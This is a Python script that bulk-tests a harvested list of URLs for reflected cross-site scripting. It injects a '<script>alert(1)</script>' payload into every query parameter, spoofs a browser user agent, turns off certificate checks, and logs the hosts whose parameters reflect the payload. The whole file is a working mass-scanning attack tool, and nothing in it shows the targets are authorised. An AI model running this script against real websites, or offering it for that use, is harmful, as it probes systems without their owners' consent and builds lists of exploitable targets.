import json, requests, urllib3, re, time
from urllib.parse import urlparse, parse_qs

urllib3.disable_warnings()
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
urls = json.load(open('/tmp/all_param_urls.json'))
print(f"Testing {len(urls)} URLs with XSS payloads...", flush=True)

payload = '<script>alert(1)</script>'
found = []
count = 0
for url in urls:
    try:
        parsed = urlparse(url)
        if not parsed.query:
            continue
        params = parse_qs(parsed.query)
        for param in params:
            test_url = url.replace(f"{param}={params[param][0]}", f"{param}={requests.utils.quote(payload)}")
            try:
                r = requests.get(test_url, headers={'User-Agent': UA}, verify=False, timeout=5, allow_redirects=True)
                if payload in r.text:
                    found.append({"url": test_url, "param": param})
                    print(f"  [HOT] {urlparse(url).netloc} ?{param}=", flush=True)
            except:
                pass
    except:
        pass
    count += 1
    if count % 500 == 0:
        print(f"  Checked {count}/{len(urls)}, found: {len(found)}", flush=True)

print(f"\nTotal found: {len(found)}", flush=True)
json.dump(found, open('/tmp/param_hunt_results.json','w'), indent=2)